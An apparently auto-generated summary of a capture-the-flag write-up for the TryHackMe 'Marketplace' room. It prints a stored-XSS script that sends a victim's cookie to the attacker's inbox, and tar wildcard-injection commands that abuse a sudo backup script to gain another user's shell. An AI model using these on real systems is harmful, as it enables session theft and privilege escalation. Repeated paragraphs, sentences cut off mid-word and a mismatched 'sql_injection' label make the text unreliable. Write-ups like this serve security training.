# Marketplace

> Companion write-up derived from a structured playbook.
> Technique ID: `TECH-A55015AB37EF553A`
> Repository: ChrisPritchard/ctf-writeups
> Original path: tryhackme-rooms/marketplace.md
> Source: https://github.com/ChrisPritchard/ctf-writeups/blob/44f7d6b618d32e84c253de469c92d5eaefad8602/tryhackme-rooms/marketplace.md
> License: not stated
> Validation: unverified
> Verification: imported
> Category: web_exploitation

**Category:** `web_exploitation`
**Subcategory:** `sql_injection`
**Platform:** TryHackMe
**Difficulty:** 

## Description

2. The site was a simple marketplace: you could sign up and create listings, but the image upload was disabled. I experimented with this but was unable to re-enable it. 3. With a listing, you could report it at which point you would receive a message saying the admin is/has reviewed it. You could also send messages. This was the first exploit, when combined with the discovery that the description field of listings allowed script tags (stored XSS). I created a new listing with the following description: 4. Once created I could confirm that my user was getting my cookie, and after reporting the new listing shortly thereafter I got the admin's cookie as well. This allowed me to assume the admin

## Concept

2. The site was a simple marketplace: you could sign up and create listings, but the image upload was disabled. I experimented with this but was unable to re-enable it. 3. With a listing, you could report it at which point you would receive a message saying the admin is/has reviewed it. You could also send messages. This was the first exploit, when combined with the discovery that the description field of listings allowed script tags (stored XSS). I created a new listing with the following description: 4. Once created I could confirm that my user was getting my cookie, and after reporting the new listing shortly thereafter I got the admin's cookie as well. This allowed me to assume the admin

## Objective

Reproduce the documented solution for Marketplace and recover the flag.

## Validation Notes

Extracted from a public write-up; not independently reproduced or executed in a challenge environment.

## Indicators

- Exploit 1 - XSS
- Exploit 3 - Wildcard Expansion

## Tools

sqlmap, hashcat, docker

## Phases

### exploitation: Exploit 1 - XSS

2. The site was a simple marketplace: you could sign up and create listings, but the image upload was disabled. I experimented with this but was unable to re-enable it. 3. With a listing, you could report it at which point you would receive a message saying the admin is/has reviewed it. You could also send messages. This was the first exploit, when combined with the discovery that the description field of listings allowed script tags (stored XSS). I created a new listing with the following descr

Documented artifact:

const XHR = new XMLHttpRequest();
XHR.open('POST', '/contact/myuser');
  XHR.setRequestHeader( 'Content-Type', 'application/x-www-form-urlencoded' );
  XHR.send('message='+escape(document.cookie));

### exploitation: Exploit 3 - Wildcard Expansion

8. sudo -l for jake revealed: The contents of backup.sh, which were not writable by jake, was: This is pretty obviously tar wildcard expansion, as detailed here: https://materials.rangeforce.com/tutorial/2019/11/08/Linux-PrivEsc-Wildcard/ (Pretty obvious once you've done it before I mean; the tar cf whatever * is fairly distinctive.) 9. To jump to michael I did the following: echo "/bin/bash -p" > demo.sh touch -- "--checkpoint=1" touch -- "--checkpoint-action=exec=sh demo.sh" sudo -u michael /o

```bash
#!/bin/bash
echo "Backing up files...";
tar cf /opt/backups/backup.tar *
```

**Expected:** User jake may run the following commands on the-marketplace:
    (michael) NOPASSWD: /opt/backups/backup.sh

## Source

- Repository: `ChrisPritchard/ctf-writeups`
- Path: `tryhackme-rooms/marketplace.md`
- Commit: `44f7d6b618d32e84c253de469c92d5eaefad8602`
- URL: https://github.com/ChrisPritchard/ctf-writeups/blob/44f7d6b618d32e84c253de469c92d5eaefad8602/tryhackme-rooms/marketplace.md

This companion is a derived methodology document, not a copy of the
original article. See the source URL for the author's full text.
